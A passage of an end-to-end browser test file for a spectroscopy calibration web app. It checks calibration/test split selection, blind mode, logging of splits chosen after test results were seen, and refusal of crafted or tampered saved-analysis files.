  const dxRecord = await stored(dx.key);
  check(
    "split: the new split is logged as chosen after test results were seen (signed, in both logs), the excluded row carried over, the previous split left",
    [
      ksNow.split.method,
      ksNow.split.afterTestResultsSeen,
      own(ksState.curationLog).map((e) => [e.action, e.id ?? null, e.testSeen, signed(e)]),
      own(ksState.exposures).filter((e) => e.how === SEEN).map(signed),
      ksState.excluded.map((e) => e.id),
      own(dxRecord.curation).filter((e) => e.action === "split left").map((e) => [e.to, e.testSeen, signed(e)]),
      own(dxRecord.exposures).filter((e) => e.how === SEEN).length,
    ],
    ["kennard-stone", true, [["split applied", null, true, true], ["excluded", dropped, true, true]], [true], [dropped], [["another split (Kennard–Stone, 15 test)", true, true]], 1],
  );
  check(
    "split: its button and the card say so, prominently",
    await sp.evaluate(() => [
      document.getElementById("split-line").textContent,
      /Kennard–Stone on the spectra as in the file/.test(document.getElementById("split-state").textContent),
      document.querySelector("#split-state .split-late")?.textContent ?? "",
    ]),
    ["Kennard–Stone, 15 test, chosen here · after seeing test results · 7 splits previewed", true, " Chosen after test results of this file had been seen (logged)."],
  );
  check("split: the blind-mode log shows it", (await sp.evaluate(() => globalThis.patworksPage.logLines("blind"))).some((line) => /^Kennard–Stone on the spectra as in the file.*replacing DUPLEX.*: split changed after test results were seen/.test(line)), true);
  check("split: applied without blind, its results show, and Keep the new test set blind is ticked again", [(await sp.textContent("#tile-rmsep")) !== "hidden", await sp.isChecked("#split-blind")], [true, true]);

  // Save: version 4, with the split; the file's record and the logs travel with it.
  const save = async () => {
    const [file] = await Promise.all([sp.waitForEvent("download"), sp.locator("#analysis-save").tap()]);
    return JSON.parse(await readFile(await file.path(), "utf8"));
  };
  const ksFile = await save();
  check(
    "split: a saved analysis is version 4 and carries the split (method, options, test ids, candidates)",
    [ksFile.version, ksFile.split.method, ksFile.split.space, ksFile.split.testIds, ksFile.split.notCandidates, ksFile.split.afterTestResultsSeen, ksFile.split.key === ksNow.key],
    [4, "kennard-stone", "file", ksNow.split.testIds, [dropped], true, true],
  );
  // Restore the file's roles (after test results were seen: confirmed, logged).
  check("split: Restore waits for the confirmation", await sp.isDisabled("#split-restore"), true);
  await sp.locator("#split-confirm").check();
  await sp.locator("#split-restore").tap();
  await sp.waitForFunction((k) => globalThis.patworksPage.split().key === k, baseKey);
  await idle(sp);
  const ksRecord = await stored(ksNow.key);
  check(
    "split: restored: the file's roles and record; the split's record logs the restore (signed, after test results were seen)",
    [
      (await now()).split,
      (await sp.evaluate(() => globalThis.patworksPage.numbers().ids)).length,
      await sp.textContent("#tile-rmsep"),
      own(ksRecord.curation).filter((e) => e.action === "split left").map((e) => [e.to, e.testSeen, signed(e)]),
      own(ksRecord.exposures).filter((e) => e.how === SEEN).length,
      JSON.stringify(await stored(baseKey) ?? {}).includes("split"),
    ],
    [null, 60, "–", [["the file's roles", true, true]], 2, false],
  );
  check(
    "split: back on the file's roles, the history stays in view",
    [await sp.textContent("#split-line"), /2 splits chosen in this page before[\s\S]*Changed after test results had been seen \(logged\)/.test(await sp.textContent("#split-state"))],
    ["no test set (60 calibration) · splits tried after seeing test results", true],
  );
  // A crafted file cannot choose the candidates: one whose rows left out are the 12 with the largest
  // cross-validation residuals on screen (none excluded here) is offered, but not applied.
  {
    const worst = await sp.evaluate(() => {
      const n = globalThis.patworksPage.numbers();
      const y = globalThis.patworksPage.details().y;
      return n.ids.map((id, i) => [id, Math.abs(n.outOfFold[i] - y[i])]).sort((a, b) => b[1] - a[1]).slice(0, 12).map(([id]) => id);
    });
    const testIds = await sp.evaluate(
      async ([t, out]) => {
        const pw = await import("./patworks.js");
        const file = pw.datasets.fromCSV(t, { name: "roleless.csv" });
        const included = file.ids.filter((id) => !out.includes(id));
        return (await pw.selectSamples(file.window(400, 2250), { count: included.length - 15, method: "duplex", steps: [pw.snv()], included })).testIds;
      },
      [roleless, worst],
    );
    const crafted = { schema: ksFile.schema, version: 4, requires: ["split"], study: ksFile.study, split: { method: "duplex", space: "model", count: 33, testIds, notCandidates: worst, scale: false, preprocess: "snv", from: 400, to: 2250, ranges: null } };
    await openFile("#analysis-open", "crafted.json", JSON.stringify(crafted), "application/json");
    await sp.waitForFunction(() => globalThis.patworksPage.split().card?.proposal?.file === "crafted.json");
    await sp.locator("#split-confirm").check();
    await sp.locator("#split-apply").tap();
    check(
      "split: a crafted file whose non-candidates are the 12 largest CV residuals is offered but refused; nothing changes",
      [/^Not applied: the split in crafted\.json leaves out [^.]+ as excluded, and none are excluded here/.test((await now()).card.status), (await now()).key, (await pageState()).excluded.length],
      [true, baseKey, 0],
    );
  }
  // An analysis saved with a split does not open on the file's roles: its split is offered, checked against selectSamples.
  const refused = await openFile("#analysis-open", "ks-split.json", JSON.stringify(ksFile), "application/json");
  check("split: an analysis with another split is refused and its split offered", /was saved with a split chosen in the page \(Kennard–Stone[\s\S]*Nothing changed/.test(refused), true);
  await sp.waitForFunction(() => globalThis.patworksPage.split().card?.proposal?.file === "ks-split.json");
  check("split: the offered split is the file's", (await now()).card.proposal.testIds, ksFile.split.testIds);
  await sp.locator("#split-confirm").check();
  // Its rows that were not candidates must be those excluded here: not yet, so it is refused.
  await sp.locator("#split-apply").tap();
  check(
    "split: a file's split is not applied while its non-candidate rows differ from the exclusions here",
    [/^Not applied: the split in ks-split\.json leaves out C1 as excluded, and none are excluded here\. Exclude exactly those rows here first/.test((await now()).card.status), (await now()).key],
    [true, baseKey],
  );
  await sp.evaluate(() => (document.getElementById("curation-form-panel").open = true));
  await sp.selectOption("#exclude-id", dropped);
  await sp.locator("#exclude-id-button").tap();
  await sp.locator("#split-confirm").check();
  await sp.locator("#split-apply").tap();
  await sp.waitForFunction((k) => globalThis.patworksPage.split().key === k, ksNow.key);
  await idle(sp);
  check("split: applied again, the split keeps its own blind state (not blind: results shown)", (await sp.textContent("#tile-rmsep")) !== "hidden", true);
  const reopened = await openFile("#analysis-open", "ks-split.json", JSON.stringify(ksFile), "application/json");
  check("split: on that split the file opens, every prediction the same", [/^Opened ks-split\.json: all 60 saved predictions match/.test(reopened), (await pageState()).excluded.map((e) => e.id)], [true, [dropped]]);
  // A changed split entry no longer verifies: it is a copied entry, not this browser's.
  const tampered = structuredClone(ksFile);
  const entry = tampered.curation.log.find((e) => e.action === "split applied" && !e.imported);
  entry.split.testIds = entry.split.testIds.slice().reverse();
  await openFile("#analysis-open", "tampered.json", JSON.stringify(tampered), "application/json");
  check(
    "split: a split entry changed in a file is kept as a copied entry, marked, and decides nothing",
    [(await sp.evaluate(() => globalThis.patworksPage.logLines("curation"))).some((line) => /^Split applied:.*\(from tampered\.json; recorded by another browser, or by this one before its storage was cleared, or changed since\)$/.test(line)), (await now()).key],
    [true, ksNow.key],
  );
  // A file with the file's roles does not open on a split.
  const plain = await (async () => {
    const copy = structuredClone(ksFile);
    delete copy.split;
    delete copy.requires;
    copy.version = 2;
    return openFile("#analysis-open", "plain.json", JSON.stringify(copy), "application/json");
  })();
  check("split: an analysis with the file's roles is refused on a split (Restore first)", /saved with the file's own roles[\s\S]*Restore the file's roles/.test(plain), true);
  // A reload (the file opened again) comes back to the split in use.
  await at(`${origin}/`);
  check("split: after a reload, beer has its own roles", (await now()).key, "beer");
  await openFile("#spectra-open", "roleless.csv", roleless);
  check("split: the file opened again comes back to its split", [(await now()).key, (await now()).split?.method], [ksNow.key, "kennard-stone"]);

  // Beer: its published split is replaced only behind an explicit choice (and logged as after seeing test results).
  await sp.locator("#study-beer").tap();
  await idle(sp);
  const beerFile = await save();
  await sp.locator("#split-toggle").tap();
  await sp.waitForFunction(() => globalThis.patworksPage.split().card?.gate !== undefined);
  const gated = (await now()).card;
  check("split: beer: Replace the file's split must be ticked first, with its warning", [gated.gate, gated.previewEnabled, /Appendix A2[\s\S]*not comparable with the file's/.test(gated.text)], [true, false, true]);
  await sp.locator("#split-replace").check();
  const beerProposal = await choose({ method: "duplex", space: "model", test: 20 });
  check("split: beer: DUPLEX on SNV spectra, 20 test: selectSamples's", beerProposal.proposal.testIds, (await viaApi("", "beer", { method: "duplex", space: "model", test: 20 })).testIds);
  check("split: beer's test results were on screen: confirmation asked", [beerProposal.seenBlock, beerProposal.applyEnabled], [true, false]);
  await sp.locator("#split-confirm").check();
  await sp.locator("#split-apply").tap();
  await sp.waitForFunction(() => globalThis.patworksPage.split().key !== "beer");
  await idle(sp);
  const beerSplit = await now();
  check(
    "split: beer's split is its own study, blind, logged as changed after test results were seen",
    [/^beer~split-[0-9a-f]{16}$/.test(beerSplit.key), await sp.textContent("#tile-rmsep"), own((await pageState()).exposures).filter((e) => e.how === SEEN).length, JSON.stringify(await stored("beer") ?? {}).includes("split")],
    [true, "hidden", 1, false],
  );
  await sp.locator("#reveal").tap();
  const beerNumbers = await sp.evaluate(() => globalThis.patworksPage.numbers());
  check("split: beer's refit equals the API's", gap(beerNumbers, await apiFit("", "beer", beerSplit.split.testIds, beerNumbers.lv)) <= 1e-9, true);
  const run = await sp.evaluate(async (text) => {
    const AsyncFunction = (async () => {}).constructor;
    const { cv, evaluation } = await new AsyncFunction(text.replace(/\n\(\{ cv, evaluation \}\);$/, "\nreturn { cv, evaluation };"))();
    return { rmsecv: cv.rmse, rmsep: evaluation.rmse, test: evaluation.rows.map((r) => r.predicted) };
  }, await sp.textContent("#code"));
  check(
    "split: beer's generated code, executed, gives the page's numbers (≤ 1e-9)",
    Math.max(Math.abs(run.rmsecv - beerNumbers.rmsecv), Math.abs(run.rmsep - beerNumbers.rmsep), ...run.test.map((v, i) => Math.abs(v - beerNumbers.testPredictions[i]))) <= 1e-9,
    true,
  );
  check("split: an analysis of beer's own roles is refused on beer's split", /saved with the file's own roles/.test(await openFile("#analysis-open", "beer-roles.json", JSON.stringify(beerFile), "application/json")), true);
  const beerSplitFile = await save();

  // iPad: every control of the card at least 44 px tall and labelled; the card fits, landscape and portrait.
  await choose({ method: "kennard-stone", space: "scores", test: 20 });
  const layout = () =>
    sp.evaluate(() => {
      const card = document.getElementById("split-card");
      if (document.getElementById("split-toggle").getBoundingClientRect().height < 44) return { small: ["split-toggle"] };
      const visible = (e) => e.offsetParent !== null && e.getClientRects().length > 0;
      const controls = [...card.querySelectorAll("button, select, input:not([type=checkbox]), summary, label.check")].filter(visible);
      return {
        small: controls.filter((e) => e.getBoundingClientRect().height < 44).map((e) => e.id || e.textContent.slice(0, 30)),
        unlabelled: [...card.querySelectorAll("button, select, input")].filter((e) => visible(e) && !(e.labels?.length || e.getAttribute("aria-label") || e.textContent.trim())).map((e) => e.id),
        overflow: card.scrollWidth > card.clientWidth + 1 || document.documentElement.scrollWidth > window.innerWidth + 1,
      };
    });
  check("split: iPad landscape: the card's controls are ≥ 44 px, labelled, and it fits", await layout(), { small: [], unlabelled: [], overflow: false });
  await sp.setViewportSize({ width: 810, height: 1080 });
  check("split: iPad portrait: the same", await layout(), { small: [], unlabelled: [], overflow: false });
  await sp.setViewportSize({ width: 1080, height: 810 });

  // A page of the earlier build, in the same browser: it shows beer with its own roles, never touches the split records, and refuses a version-4 file.
  const oldPage = await splitContext.newPage();
  const oldErrors = [];
  oldPage.on("pageerror", (error) => oldErrors.push(error.message));
  const oldReachable = (await oldPage.goto(`${origin}/old-page/`)).ok();
  if (!oldReachable && process.env.CI) check(`split: the page of commit ${OLD_PAGE_COMMIT} is available from git (CI needs the full history)`, false, true);
  else if (!oldReachable) console.log(`skip split: the page of commit ${OLD_PAGE_COMMIT} is not available from git here`);
  else {
    const splitRaw = () => sp.evaluate((k) => localStorage.getItem(`patworks-online:${k}:logs:v4`), beerSplit.key);
    const beerRaw = () => sp.evaluate(() => localStorage.getItem("patworks-online:beer:logs:v4"));
    const rawBefore = await splitRaw();
    const beerBefore = await beerRaw();
    // This build's records (schema 5, splits 6) tell the earlier page that a newer build exists: it stops at once.
    await oldPage.waitForFunction(() => globalThis.patworksPage && !document.getElementById("outdated").hidden, null, { timeout: 60000 });
    await oldPage.waitForTimeout(1000);
    check(
      "split: the earlier page reads this build's record of beer, takes itself as outdated, and leaves beer's and the split's records as they were",
      [await oldPage.isVisible("#outdated"), (await splitRaw()) === rawBefore, (await beerRaw()) === beerBefore, oldErrors],
      [true, true, true, []],
    );
    await oldPage.close();
    // In a browser without this build's records the earlier page is current: it refuses the version-4 split file instead of misreading it.
    const freshContext = await browser.newContext({ ...devices["iPad (gen 7) landscape"], serviceWorkers: "block" });
    const oldFresh = await freshContext.newPage();
    const freshErrors = [];
    oldFresh.on("pageerror", (error) => freshErrors.push(error.message));
    await oldFresh.goto(`${origin}/old-page/`);
    await oldFresh.waitForFunction(() => globalThis.patworksPage && document.getElementById("tile-rmsecv").textContent !== "–", null, { timeout: 60000 });
    await idle(oldFresh);
    await oldFresh.setInputFiles("#analysis-open", { name: "beer-split.json", mimeType: "application/json", buffer: Buffer.from(JSON.stringify(beerSplitFile)) });
    await oldFresh.waitForFunction(() => /beer-split\.json/.test(document.getElementById("file-status").textContent));
    check(
      "split: in a browser without this build's records, the earlier page shows beer with its own roles and refuses the version-4 file",
      [await oldFresh.evaluate(() => globalThis.patworksPage.numbers().key), /is not a saved analysis of a version this page reads/.test(await oldFresh.textContent("#file-status")), freshErrors],
      ["beer", true, []],
    );
    await freshContext.close();
    await at(`${origin}/`);
    check("split: after the earlier page, a reload of this page comes back to beer's split", (await now()).key, beerSplit.key);
  }
  await splitContext.close();
}

// ---------------------------------------------------------------- calibration and test split: review
// Test results seen are remembered across a reload and in another tab (a
// signed note in the file's split notes); a split of a file whose own test
// set is blind is refused; a blind export withholds the file's test
// references whatever split is in use; a banner says when a split replaces
// beer's published one; a stale tab cannot restore; an earlier page never
// rewrites a split's record (schema 5) and names it in its storage warning.
{
  const rv = await browser.newContext({ ...devices["iPad (gen 7) landscape"], serviceWorkers: "block", acceptDownloads: true });
  const a = await rv.newPage();
  a.on("console", (message) => message.type() === "error" && errors.push(`split review: ${message.text()}`));
  a.on("pageerror", (error) => errors.push(`split review: ${error.message}`));
  a.on("request", (request) => request.url().startsWith(origin) || foreign.push(request.url()));
  const go = async (target, url) => {
    await target.goto(url);
    await target.waitForFunction(() => globalThis.patworksPage && document.getElementById("tile-rmsecv").textContent !== "–");
    await idle(target);
  };
  const splitOf = (target) => target.evaluate(() => globalThis.patworksPage.split());
  const choose = async (target, { method = "duplex", test = 20 } = {}) => {
    await target.selectOption("#split-method", method);
    await target.selectOption("#split-space", "model");
    await target.fill("#split-test", String(test));
    await target.locator("#split-test").dispatchEvent("change");
    await target.locator("#split-preview").tap();
    await target.waitForFunction(() => globalThis.patworksPage.split().card.proposal);
    return (await splitOf(target)).card;
  };
  // A2's results on screen, then Blind, then a reload: still seen (and in a second tab with ?blind=1).
  await go(a, `${origin}/?lv=4`);
  await a.locator("#blind").check();
  await go(a, `${origin}/?lv=4`);
  const b = await rv.newPage();
  await go(b, `${origin}/?blind=1`);
  const notes = await a.evaluate(() => JSON.parse(localStorage.getItem("patworks-online:beer:split-notes:v1") ?? "null"));
  check(
    "split review: A2's results shown, then blind and a reload: still on record as seen (a note in the file's split notes), here and in another tab",
    [await a.textContent("#tile-rmsep"), (await splitOf(a)).seen, (await splitOf(b)).seen, notes?.shown?.map((n) => n.value)],
    ["hidden", true, true, ["beer"]],
  );
  await b.close();
  // While A2's test set is blind, a split (which would show its test rows' references) is refused.
  await a.locator("#split-toggle").tap();
  await a.waitForFunction(() => globalThis.patworksPage.split().card);
  await a.locator("#split-replace").check();
  const blocked = await choose(a);
  await a.locator("#split-confirm").check();
  check(
    "split review: the file's own test set blind: Apply is unavailable, and says why",
    [blocked.fileBlind, (await splitOf(a)).card.applyEnabled, /test set is blind[\s\S]*lock and show test results/.test((await splitOf(a)).card.text)],
    [true, false, true],
  );
  // Locked (logged in A2's own log), the split can be applied; blind by default.
  await a.locator("#reveal").tap();
  const ready = await choose(a);
  await a.locator("#split-confirm").check();
  check("split review: once A2 is locked and shown, Apply is available", [ready.fileBlind, (await splitOf(a)).card.applyEnabled], [false, true]);
  await a.locator("#split-apply").tap();
  await a.waitForFunction(() => globalThis.patworksPage.split().key !== "beer");
  await idle(a);
  const beerSplit = await splitOf(a);
  check(
    "split review: beer's split carries a banner saying it is not Appendix A2's, with Restore",
    await a.evaluate(() => [document.getElementById("split-banner").hidden, document.getElementById("split-banner-text").textContent]),
    [false, "This is your split of beer, chosen in this page, not the published split of Appendix A2: every number on this page is of this split."],
  );
  // The example beer CSV while the split is blind: neither A2's test rows nor the split's carry references.
  const [example] = await Promise.all([a.waitForEvent("download"), a.locator("#script-example").tap()]);
  const rows = (await readFile(await example.path(), "utf8")).trim().split("\n").slice(1).map((line) => line.split(","));
  const withheld = new Set([...Array.from({ length: 20 }, (_, i) => `T${i + 1}`), ...beerSplit.split.testIds]);
  check(
    "split review: the blind example file withholds the references of A2's test rows and of the split's",
    [example.suggestedFilename(), rows.filter((cells) => withheld.has(cells[0])).every((cells) => cells[2] === ""), rows.filter((cells) => !withheld.has(cells[0])).every((cells) => cells[2] !== ""), withheld.size > 20],
    ["beer-blind.csv", true, true, true],
  );
  // The default address resumes the split, under its banner.
  await go(a, `${origin}/`);
  check("split review: the default address resumes beer's split, with the banner", [(await splitOf(a)).key, await a.isVisible("#split-banner")], [beerSplit.key, true]);
  // Grow the split's log (results seen at several counts), then a stale tab cannot restore.
  await a.locator("#reveal").tap();
  for (const lv of ["3", "5", "6", "7", "8"]) await a.selectOption("#lv", lv);
  const stale = await rv.newPage();
  stale.on("pageerror", (error) => errors.push(`split review stale: ${error.message}`));
  await go(stale, `${origin}/`);
  for (const target of [a, stale]) {
    await target.locator("#split-banner-restore").tap();
    await target.waitForFunction(() => globalThis.patworksPage.split().card);
    await target.locator("#split-confirm").check();
  }
  await a.locator("#split-restore").tap();
  await a.waitForFunction(() => globalThis.patworksPage.split().key === "beer");
  await idle(a);
  const before = await a.evaluate((k) => localStorage.getItem(`patworks-online:${k}:logs:v4`), beerSplit.key);
  await stale.locator("#split-restore").tap();
  check(
    "split review: a tab whose split was restored in another tab cannot restore it again (nothing written)",
    [/changed in another tab/.test((await splitOf(stale)).card.status), await a.evaluate((k) => localStorage.getItem(`patworks-online:${k}:logs:v4`), beerSplit.key) === before, JSON.parse(before).schema],
    [true, true, 6],
  );
  await stale.close();
  // A page of the earlier build with full storage: it names the split's record as such, takes itself as outdated on reading it, and never rewrites it.
  const old = await rv.newPage();
  const reachable = (await old.goto(`${origin}/old-page/`)).ok();
  if (!reachable && process.env.CI) check(`split review: the page of commit ${OLD_PAGE_COMMIT} is available from git`, false, true);
  else if (reachable) {
    // This build's records (beer's, schema 5) tell the earlier page at once that a newer build exists: it writes nothing.
    await old.waitForFunction(() => globalThis.patworksPage && !document.getElementById("outdated").hidden, null, { timeout: 60000 });
    await a.close();
    await old.waitForTimeout(1000);
    const after = await old.evaluate((k) => localStorage.getItem(`patworks-online:${k}:logs:v4`), beerSplit.key);
    check("split review: the earlier page is outdated by this build's records and leaves the split's record whole", [await old.isVisible("#outdated"), after === before], [true, true]);
    await old.evaluate(() => Object.keys(localStorage).filter((key) => key.startsWith("junk:")).forEach((key) => localStorage.removeItem(key)));
    await old.close();
    const fresh = await rv.newPage();
    await go(fresh, `${origin}/`);
    check("split review: afterwards this page still has the split's history", /1 split chosen in this page before/.test(await fresh.textContent("#split-state")), true);
  }
  await rv.close();
}

// ---------------------------------------------------------------- calibration and test split: final review
// A split chosen again without test results seen is said as such (never as
// seen); saved files name what they require; the banner's Restore moves the
// focus to the confirmation; a split is not resumed while its file's own
// test set is blind.
{
  const fc = await browser.newContext({ ...devices["iPad (gen 7) landscape"], serviceWorkers: "block", acceptDownloads: true });
  const f = await fc.newPage();
  f.on("console", (message) => message.type() === "error" && errors.push(`split final: ${message.text()}`));
  f.on("pageerror", (error) => errors.push(`split final: ${error.message}`));
  f.on("request", (request) => request.url().startsWith(origin) || foreign.push(request.url()));
  const go = async (target, url) => {
    await target.goto(url);
    await target.waitForFunction(() => globalThis.patworksPage && document.getElementById("tile-rmsecv").textContent !== "–");
    await idle(target);
  };
  const splitOf = (target) => target.evaluate(() => globalThis.patworksPage.split());
  const stateOf = (target) => target.evaluate(() => globalThis.patworksPage.state());
  const choose = async (target, { method = "duplex", space = "model", test = 15 } = {}) => {
    await target.selectOption("#split-method", method);
    await target.selectOption("#split-space", space);
    await target.fill("#split-test", String(test));
    await target.locator("#split-test").dispatchEvent("change");
    await target.locator("#split-preview").tap();
    await target.waitForFunction(() => globalThis.patworksPage.split().card.proposal);
    return (await splitOf(target)).card;
  };
  const apply = async (target) => {
    const before = (await splitOf(target)).key;
    await target.locator("#split-apply").tap();
    await target.waitForFunction((k) => globalThis.patworksPage.split().key !== k, before);
    await idle(target);
    return splitOf(target);
  };
  await go(f, `${origin}/`);
  const roleless = await f.evaluate(async () => {
    const pw = await import("./patworks.js");
    const beer = await pw.datasets.load("beer");
    const lines = [["id", "extract (% Plato)", ...Array.from(beer.axis, String)].join(",")];
    for (let i = 0; i < beer.rows; i++) lines.push([beer.ids[i], beer.y[i], ...Array.from(beer.X.subarray(i * beer.cols, (i + 1) * beer.cols), String)].join(","));
    return lines.join("\n") + "\n";
  });
  const openFile = async (selector, name, text, type = "text/csv") => {
    await f.setInputFiles(selector, { name, mimeType: type, buffer: Buffer.from(text) });
    await f.waitForFunction((n) => document.getElementById("file-status").textContent.includes(n), name, { timeout: 30000 });
    await idle(f);
    return f.textContent("#file-status");
  };
  await openFile("#spectra-open", "roleless.csv", roleless);
  await f.locator("#split-toggle").tap();
  await f.waitForFunction(() => globalThis.patworksPage.split().card);
  await choose(f, { method: "duplex" });
  const first = await apply(f);
  // A second split, nothing seen (the first is blind and never locked): confirmation asked, said as "chosen again".
  const again = await choose(f, { method: "kennard-stone", space: "file" });
  check(
    "split final: a second split with no test results seen asks for the confirmation, naming an earlier split (not results seen)",
    [again.seenBlock, again.applyEnabled, /A split of this file was chosen here before, so its test results may have been seen/.test(again.text), /have been seen in this browser/.test(again.text)],
    [true, false, true, false],
  );
  await f.locator("#split-confirm").check();
  const second = await apply(f);
  const secondState = await stateOf(f);
  const ownCuration = secondState.curationLog.filter((e) => !e.imported);
  check(
    "split final: it is logged as chosen again, not as seen: no 'seen' blind-mode entry, the red mark says 'chosen again'",
    [
      ownCuration.map((e) => [e.action, e.testSeen, e.chosenAgain ?? false]),
      secondState.exposures.filter((e) => !e.imported).map((e) => e.how),
      await f.textContent("#split-line"),
      /Chosen again after an earlier split of this file: its results may have been seen \(logged\)\./.test(await f.textContent("#split-state")),
      second.split.chosenAgain,
      second.split.afterTestResultsSeen,
    ],
    [[["split applied", false, true]], [], "Kennard–Stone, 15 test, chosen here · chosen again · 2 splits previewed", true, true, false],
  );
  // A later exclusion there is not "after test results were seen".
  await f.evaluate(() => (document.getElementById("curation-form-panel").open = true));
  const calId = (await f.evaluate(() => globalThis.patworksPage.numbers().ids))[0];
  await f.selectOption("#exclude-id", calId);
  await f.locator("#exclude-id-button").tap();
  check(
    "split final: an exclusion in that split is not logged as after seeing test results",
    (await stateOf(f)).curationLog.filter((e) => !e.imported && e.id === calId).map((e) => [e.action, e.testSeen]),
    [["excluded", false]],
  );
  // The first split's record says it was left, chosen again, and holds no seen entry either.
  const firstRecord = await f.evaluate((k) => JSON.parse(localStorage.getItem(`patworks-online:${k}:logs:v4`)), first.key);
  check(
    "split final: the split left says the same (chosen again, not seen)",
    [firstRecord.curation.filter((e) => e.action === "split left").map((e) => [e.testSeen, e.chosenAgain]), firstRecord.exposures.map((e) => e.how)],
    [[[false, true]], []],
  );
  // The banner's Restore opens the card with the focus on the confirmation.
  await f.locator("#split-toggle").tap();
  await f.locator("#split-banner-restore").tap();
  await f.waitForFunction(() => document.activeElement?.id === "split-confirm", null, { timeout: 5000 }).catch(() => {});
  check("split final: Restore the file's roles… moves the focus to the confirmation", await f.evaluate(() => document.activeElement?.id), "split-confirm");

  // Saved files name what they require; a file that does not is refused.
  const [download] = await Promise.all([f.waitForEvent("download"), f.locator("#analysis-save").tap()]);
  const saved = JSON.parse(await readFile(await download.path(), "utf8"));
  check("split final: a saved analysis with a split is version 4 and requires it", [saved.version, saved.requires], [4, ["split"]]);
  const opened = async (name, json) => openFile("#analysis-open", name, JSON.stringify(json), "application/json");
  check(
    "split final: refused: a split not listed in requires, a version 4 file without requires, an unknown requirement, an unreadable model",
    [
      /it carries a split but does not list it among what it requires/.test(await opened("no-split-required.json", { ...saved, requires: ["later-preprocessing"] })),
      /without the list of features it needs/.test(await opened("no-requires.json", (({ requires, ...rest }) => rest)(saved))),
      // ("classes", PLS-DA, is known to this page: an unknown requirement and an unknown model are named instead.)
      /needs a newer version of this page: it uses spectral-unicorns\./.test(await opened("unknown-feature.json", { ...saved, requires: ["split", "spectral-unicorns"] })),
      /cannot read its model \("kernel-pls"\)/.test(await opened("bad-model.json", { ...saved, settings: { ...saved.settings, model: "kernel-pls" } })),
      (await splitOf(f)).key,
    ],
    [true, true, true, true, second.key],
  );
  check("split final: the file itself opens, every prediction the same", /all 60 saved predictions match/.test(await opened("saved.json", saved)), true);
  await fc.close();

  // A split is not resumed while its file's own test set is blind (made blind in a tab opened before the split).
  const bc = await browser.newContext({ ...devices["iPad (gen 7) landscape"], serviceWorkers: "block" });
  const t1 = await bc.newPage();
  t1.on("pageerror", (error) => errors.push(`split final blind: ${error.message}`));
  const t2 = await bc.newPage();
  t2.on("pageerror", (error) => errors.push(`split final blind: ${error.message}`));
  await go(t1, `${origin}/?lv=4`);
  await go(t2, `${origin}/?lv=4`);
  await t2.locator("#split-toggle").tap();
  await t2.waitForFunction(() => globalThis.patworksPage.split().card);
  await t2.locator("#split-replace").check();
  await choose(t2, { method: "duplex", test: 20 });
  await t2.locator("#split-confirm").check();
  const beerSplit = await apply(t2);
  await t1.locator("#blind").check();
  await idle(t1);
  const t3 = await bc.newPage();
  t3.on("pageerror", (error) => errors.push(`split final blind: ${error.message}`));
  await go(t3, `${origin}/`);
  check(
    "split final: with beer's own test set blind, its split is not resumed: A2's roles, hidden, and a note saying why",
    [(await splitOf(t3)).key, await t3.textContent("#tile-rmsep"), /is in use for this file but not shown while the file's own test set is blind/.test(await t3.textContent("#split-state")), await t3.isVisible("#split-banner")],
    ["beer", "hidden", true, false],
  );
  await t3.locator("#reveal").tap();
  await go(t3, `${origin}/`);
  check("split final: locked, beer's split is resumed again", (await splitOf(t3)).key, beerSplit.key);
  await bc.close();
}

// ------------------------------------------------------------------
// Housekeeping (wave 6): Run it here runs the code shown; the split comes
// back when its file's test set is unblinded in the same tab; the minus sign
// U+2212 in numeric fields; a "build" message far above this page's schema.
{
  const hk = await browser.newContext({ ...devices["iPad (gen 7) landscape"], serviceWorkers: "block" });
  const watch = (target, label) => {
    target.on("console", (message) => message.type() === "error" && errors.push(`housekeeping ${label}: ${message.text()}`));
    target.on("pageerror", (error) => errors.push(`housekeeping ${label}: ${error.message}`));
    target.on("request", (request) => request.url().startsWith(origin) || foreign.push(request.url()));
    return target;
  };
  const go = async (target, url) => {
    await target.goto(url);
    await target.waitForFunction(() => globalThis.patworksPage && /\n\(\{ [^}]* \}\);$/.test(document.getElementById("code").textContent));
    await idle(target);
  };
  const h = watch(await hk.newPage(), "run");
  // The code panel's text, edited as a person (or a test) could: Run it here must run what is shown.
  // The page writes the code once more when it knows its build, which can be after the first fit: an edit before that would be lost.
  const alter = async (target, from, to) => (await buildShown(target)) && target.evaluate(([a, b]) => {
    const code = document.getElementById("code");
    const before = code.textContent;
    code.textContent = before.replace(a, b);
    return code.textContent !== before;
  }, [from, to]);
  const runHere = async (target) => {
    await target.evaluate(() => {
      document.getElementById("code-panel").open = true;
      document.getElementById("code-status").textContent = "";
    });
    await target.locator("#code-run").tap();
    await target.waitForFunction(() => /results|failed/.test(document.getElementById("code-status").textContent), null, { timeout: 120000 });
    return target.textContent("#code-status");
  };

  // 1. Regression: the code shown, run in a worker; an altered code shows as different.
  await go(h, `${origin}/?lv=4`);
  check("housekeeping: Run it here (regression) agrees with the plots", /^Same results: 40 cross-validation and 20 test predictions, largest difference from the plots 0\.0e\+0 % Plato\. RMSECV 1\.1864, RMSEP 0\.7922\./.test(await runHere(h)), true);
  check("housekeeping: altered shown code (folds: 4) is run as shown: Different results", [await alter(h, "folds: 5", "folds: 4"), /^Different results: 40 cross-validation and 20 test predictions, largest difference from the plots [1-9]/.test(await runHere(h))], [true, true]);
  await go(h, `${origin}/?lv=4`);
  check("housekeeping: altered shown code (3 LV instead of 4) is run as shown: Different results", [await alter(h, "pw.pls({ components: 4", "pw.pls({ components: 3"), /^Different results: /.test(await runHere(h))], [true, true]);
  await go(h, `${origin}/?lv=4`);
  check(
    "housekeeping: shown code that throws fails Run it here with its own error",
    [await alter(h, "\nconst template = ", '\nthrow new Error("altered on purpose");\nconst template = '), await runHere(h)],
    [true, "The API call failed: Error: altered on purpose"],
  );
  // It runs in a worker, never on the page: a statement added to the code sets nothing on the page.
  await go(h, `${origin}/?lv=4`);
  check(
    "housekeeping: the shown code runs in a worker, not on the page (a global it sets stays off the page), and only its last line changes",
    [await alter(h, "\nawait pw.load();", "\nawait pw.load();\nglobalThis.__housekeepingRan = 1;"), /^Same results: /.test(await runHere(h)), await h.evaluate(() => "__housekeepingRan" in globalThis)],
    [true, true, false],
  );
  // 2. PLS-DA: the same helper; an altered code shows as different.
  await go(h, `${origin}/?model=plsda&classes=${encodeURIComponent("cut:10.6,11.5")}`);
  check("housekeeping: Run it here (PLS-DA) agrees", /^Same results: 420 class predictions .* 0 different;/.test(await runHere(h)), true);
  check("housekeeping: altered PLS-DA shown code (folds: 4) is run as shown: Different results", [await alter(h, "folds: 5", "folds: 4"), /^Different results: 420 class predictions .* [1-9]\d* different;/.test(await runHere(h))], [true, true]);
